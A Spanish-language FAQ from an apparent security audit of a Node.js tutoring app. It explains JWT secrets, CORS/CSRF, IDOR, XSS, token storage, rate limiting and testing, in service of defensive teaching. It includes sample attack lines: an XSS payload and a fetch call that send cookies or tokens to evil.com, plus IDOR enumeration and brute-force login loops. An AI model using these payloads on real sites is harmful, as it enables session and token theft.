# ❓ PREGUNTAS FRECUENTES - AUDITORÍA DE SEGURIDAD

---

## 🔐 AUTENTICACIÓN & TOKENS

### P: ¿Qué significa "JWT Secret débil"?
**R:** JWT Secret es la clave para firmar tokens. Si es débil o predecible, alguien puede:
1. Falsificar tokens válidos
2. Impersonar a cualquier usuario
3. Obtener acceso indefinidamente

**Ejemplo vulnerable:**
```javascript
JWT_SECRET='your_jwt_secret_key' // ❌ Fácil de adivinar
```

**Arreglado:**
```javascript
JWT_SECRET='a7f3d9e2c4b1f6a8e9d2c5b8a1f4e7d3a6c9b2f5e8a1d4c7b0f3e6a9d2c5' // ✅ Aleatorio
```

---

### P: ¿Por qué el refresh token necesita validar el usuario?
**R:** Sin validación, si desactivas una cuenta en producción:
- El usuario sigue teniendo un refresh token válido
- Puede obtener nuevos access tokens indefinidamente
- No puede ser detenido

**Escenario:**
```
1. Usuario A loguea → Obtiene refresh token (válido 7 días)
2. Admin desactiva Usuario A
3. Usuario A intenta usar refresh token → ❌ Debería fallar pero NO lo hace
4. Usuario A sigue accediendo sin permisos → VULNERABILIDAD
```

---

### P: ¿Qué diferencia hay entre access token y refresh token?
**R:**
- **Access Token:** Corta duración (1 hora), se usa en cada request
- **Refresh Token:** Larga duración (7 días), se usa SOLO para obtener nuevo access token

**Ventaja:** Si access token se compromete, el daño es limitado a 1 hora

---

## 🚨 CORS & CSRF

### P: ¿Por qué es problema permitir todos los orígenes?
**R:** Permite ataques CSRF (Cross-Site Request Forgery):

**Ataque CSRF típico:**
```html
<!-- En sitio malicioso -->
<img src="http://mi-app.com/api/sessions/123/delete" />

<!-- Si CORS permite cualquier origen, la request se ejecuta con tu sesión -->
```

**Protección:**
```javascript
// ❌ Vulnerable
cors: { origin: '*' }

// ✅ Seguro
cors: { origin: 'https://app.tudominio.com' }
```

---

### P: ¿Puedo permitir CORS en desarrollo?
**R:** **NO** - Es la raíz de muchos problemas:

**Peligro:**
```
NODE_ENV !== 'production' → Permitir *
↓
Código funciona en dev
↓
Se pasa a producción sin cambiar NODE_ENV
↓
VULNERABLE en producción
```

**Correcto:**
```javascript
// Siempre especificar orígenes, incluso en dev
const ALLOWED_ORIGINS = [
  'http://localhost:3000',
  'http://localhost:8000',
];

cors: { origin: ALLOWED_ORIGINS }
```

---

## 🎯 AUTORIZACIÓN (IDOR)

### P: ¿Qué es IDOR?
**R:** IDOR = Insecure Direct Object Reference

**Ejemplo vulnerable:**
```javascript
// GET /api/sessions/123
// Tutor A puede ver sesión del Tutor B
// Porque no valida que la sesión pertenece a Tutor A
```

**Ataque:**
```bash
curl http://localhost:5000/api/sessions/1
# Devuelve sesión de Tutor B

curl http://localhost:5000/api/sessions/2
# Devuelve sesión de Tutor C

# Puedo iterar y ver TODAS las sesiones
```

**Arreglado:**
```javascript
// ✅ Verificar propiedad
if (session.tutorId !== req.user.id) {
  return errorResponse(res, 'Forbidden', 403);
}
```

---

### P: ¿Cómo encuentro vulnerabilidades IDOR en mi código?
**R:** Búsqueda rápida:
```javascript
// Busca estos patrones:
await Session.findByPk(sessionId)  // ❌ Sin validación
await User.findOne({ where: { id } }) // ❌ Sin validación

// Debería ser:
const obj = await Model.findByPk(id);
if (obj.userId !== req.user.id) { // ✅ Validación
  return errorResponse(res, 'Forbidden', 403);
}
```

---

## 🔓 XSS - INYECCIÓN

### P: ¿Cómo funciona un ataque XSS?
**R:** 
1. Atacante coloca código malicioso en nombre: `<img src=x onerror="fetch('http://evil.com?session='+document.cookie)">`
2. Tu app muestra el nombre sin sanitizar
3. El script se ejecuta en navegador de víctima
4. Roba cookies/sesión

**Vulnerable:**
```javascript
const name = user.firstName; // "<img src=x onerror=alert('XSS')>"
document.getElementById('output').innerHTML = `<h1>${name}</h1>`;
// ⚠️ Script ejecutado
```

**Seguro:**
```javascript
const name = user.firstName;
document.getElementById('output').textContent = name;
// ✅ Se muestra como texto literal, sin ejecutar
```

---

### P: ¿Sanitizar es lo mismo que validar?
**R:** **NO** - Son diferentes:
- **Validar:** Verificar que la entrada sea correcta (no aceptarla si no lo es)
- **Sanitizar:** Limpiar la entrada para que sea segura

**Ejemplo:**
```javascript
// Validación: Rechazar
if (name.includes('<')) {
  throw new Error('Invalid name');
}

// Sanitización: Limpiar
const safe = name.replace(/</g, '&lt;').replace(/>/g, '&gt;');
```

**En tu caso:** Usar textContent es "sanitización implícita"

---

## 🔑 TOKENS & COOKIES

### P: ¿Por qué localStorage es vulnerable?
**R:** Cualquier script JavaScript en la página puede leerlo:

```javascript
// Desde console del navegador
localStorage.getItem('token') // ✅ Funciona

// Desde cualquier script en la página
fetch('http://evil.com', {
  method: 'POST',
  body: localStorage.getItem('token') // ✅ Robo de token
});
```

**httpOnly cookies son mejores:**
```javascript
// httpOnly = No accesible desde JavaScript
res.cookie('token', token, { httpOnly: true });

// Desde console
document.cookie // ❌ No muestra httpOnly cookies

// Pero el navegador las envía automáticamente
fetch('/api/data'); // ✅ Cookie se envía automáticamente
```

---

### P: ¿Cómo implementar httpOnly cookies?
**R:** Requiere cambios en backend Y frontend:

**Backend:**
```javascript
res.cookie('accessToken', token, {
  httpOnly: true,  // ✅ No accesible desde JS
  secure: true,    // ✅ Solo HTTPS en producción
  sameSite: 'Strict', // ✅ Protege CSRF
  maxAge: 3600000  // 1 hora
});
```

**Frontend:**
```javascript
// No necesitas guardar nada - el navegador lo envía
// Pero si necesitas el token para headers personalizados,
// puedes guardarlo en memoria (no localStorage)

let accessToken = null;

async function login(email, password) {
  const response = await fetch('/api/auth/login', {
    method: 'POST',
    credentials: 'include', // ✅ Enviar cookies
    body: JSON.stringify({ email, password })
  });
  accessToken = response.data.accessToken; // En memoria (se pierde al refresh)
}
```

---

## 📧 VALIDACIÓN

### P: ¿Qué es verificación MX records?
**R:** Verifica que un dominio de email existe y acepta emails:

```bash
# Dominio válido
nslookup -type=MX gmail.com
# Devuelve MX records ✅

# Dominio fake
nslookup -type=MX fakeemail123456.com
# No devuelve nada ❌
```

**En código:**
```javascript
const dns = require('dns').promises;
const domain = 'gmail.com';
const records = await dns.resolveMx(domain); // ✅
// records = [{ exchange: 'gmail-smtp...', priority: 5 }]
```

---

### P: ¿Debería rechazar emails con dominios sin MX?
**R:** Depende de tu caso:
- **En producción:** SÍ - Previene spam
- **En desarrollo:** NO - Complica testing

**Implementación:**
```javascript
// Saltear MX check en desarrollo
if (process.env.NODE_ENV === 'production') {
  // Validar MX
} else {
  // Permitir todo en desarrollo
}
```

---

## ⏱️ RATE LIMITING

### P: ¿Qué es rate limiting?
**R:** Limita cuántos requests puede hacer un usuario en cierto tiempo:

**Sin rate limiting:**
```bash
# Atacante intenta mil veces
for i in {1..1000}; do
  curl -X POST http://localhost:5000/api/auth/login \
    -d "email=test@test.com&password=password123"
done

# Servidor se cuelga
```

**Con rate limiting:**
```bash
# Mismo intento
for i in {1..1000}; do
  curl -X POST http://localhost:5000/api/auth/login \
    -d "email=test@test.com&password=password123"
done

# Después de 5 intentos: 429 Too Many Requests
```

---

### P: ¿Cuánto rate limiting es suficiente?
**R:** Depende del endpoint:

| Endpoint | Límite | Ventana |
|----------|--------|---------|
| Login | 5 | 15 min |
| Register | 5 | 15 min |
| Forgot Password | 3 | 1 hora |
| Create Session | 50 | 15 min |
| API General | 100 | 15 min |

---

## 🧪 TESTING

### P: ¿Cómo testeo que CORS está funcionando?
**R:**
```bash
# ❌ Debería fallar
curl -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: POST" \
  http://localhost:5000/api/sessions

# ✅ Debería funcionar
curl -H "Origin: http://localhost:8000" \
  http://localhost:5000/api/sessions
```

---

### P: ¿Cómo testeo que IDOR está arreglado?
**R:**
```bash
# Token del Tutor A
TOKEN_A="eyJhbGc..."

# Crear sesión
SESSION_ID=$(curl -X POST http://localhost:5000/api/sessions \
  -H "Authorization: Bearer $TOKEN_A" \
  -d '{"tutorId":1,...}' | jq -r '.id')

# ✅ Tutor A puede ver
curl -H "Authorization: Bearer $TOKEN_A" \
  http://localhost:5000/api/sessions/$SESSION_ID
# 200 OK

# ❌ Tutor B NO puede ver
TOKEN_B="eyJhbGc..."
curl -H "Authorization: Bearer $TOKEN_B" \
  http://localhost:5000/api/sessions/$SESSION_ID
# 403 Forbidden ✅
```

---

### P: ¿Cómo testeo XSS?
**R:**
```javascript
// Crear dato con XSS
const malicious = '<img src=x onerror="alert(1)">';

// Método VULNERABLE
document.getElementById('output').innerHTML = malicious;
// ⚠️ Alert ejecutado

// Método SEGURO
document.getElementById('output').textContent = malicious;
// ✅ Se muestra como texto, sin alert
```

---

## 🚀 DEPLOYMENT

### P: ¿Qué verificar antes de ir a producción?
**R:** Checklist:
```
- [ ] JWT_SECRET y JWT_REFRESH_SECRET configurados
- [ ] CORS_ORIGIN apuntando a tu dominio
- [ ] NODE_ENV=production
- [ ] Base de datos migrada y respaldada
- [ ] Certificados SSL instalados
- [ ] Email service configurado
- [ ] Rate limiting habilitado
- [ ] Logging configurado
- [ ] Monitoreo de errores habilitado
- [ ] Backup automático configurado
```

---

### P: ¿Se puede revertir después de implementar?
**R:** **NO RECOMENDADO** - Pero técnicamente:
```bash
# Revertir último commit
git revert HEAD

# Revertir a commit específico
git checkout COMMIT_HASH -- archivo.js

# Mejor: Cherry-pick los cambios que funcionan
```

**Recomendación:** 
1. Implementa en staging primero
2. Testea exhaustivamente
3. Después va a producción

---

## 💰 IMPACTO DE NO ARREGLARLO

| Escenario | Impacto | Probabilidad |
|-----------|--------|--------------|
| XSS attack | Robo de sesiones | Alta |
| IDOR exploitation | Data leak | Alta |
| CSRF attack | Modificación no autorizada | Media |
| Brute force login | Acceso no autorizado | Media |
| Token compromise | Acceso indefinido | Baja pero crítica |

**Costo de una breach:** €10,000 - €1,000,000+ dependiendo de daño

---

## ✅ PRONTO ESTARÉ SEGURO

Después de implementar todo:
- 🔒 Autorización robusta
- 🛡️ Protección contra XSS
- ⏱️ Rate limiting activo
- 📧 Validación de email
- 🔐 Tokens seguros
- 📝 Logging detallado

**Meta:** Pasar auditoría de seguridad profesional ✅

---

**¿Más preguntas?** Revisa SECURITY_AUDIT_REPORT.md o CODIGO_CORREGIDO.md

